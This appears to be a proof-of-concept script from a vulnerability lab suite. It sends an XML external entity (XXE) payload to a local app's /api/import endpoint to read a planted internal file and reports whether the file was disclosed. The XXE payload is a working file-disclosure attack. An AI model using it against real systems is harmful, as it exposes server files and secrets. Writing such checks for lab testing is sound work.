"""PoC V04 - XXE (CWE-611). Exfiltrate a local file via external entity."""
import os
import sys

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")
REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TARGET = os.path.join(REPO, "secret_internal.txt")


def run(base: str = BASE) -> bool:
    xml = f"""<?xml version="1.0"?>
<!DOCTYPE data [ <!ENTITY xxe SYSTEM "file://{TARGET}"> ]>
<data>&xxe;</data>"""
    print(f"[V04] POST /api/import with external entity -> file://{TARGET}")
    r = requests.post(f"{base}/api/import", data=xml,
                      headers={"Content-Type": "application/xml"}, timeout=5)
    data = r.json()
    parsed = data.get("parsed", "")
    print(f"[V04] disclosed file content:\n{parsed}")
    ok = "INTERNAL_FILE_DISCLOSED" in parsed
    print(f"[V04] RESULT: {'VULNERABLE - local file exfiltrated' if ok else 'blocked: ' + str(data)}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
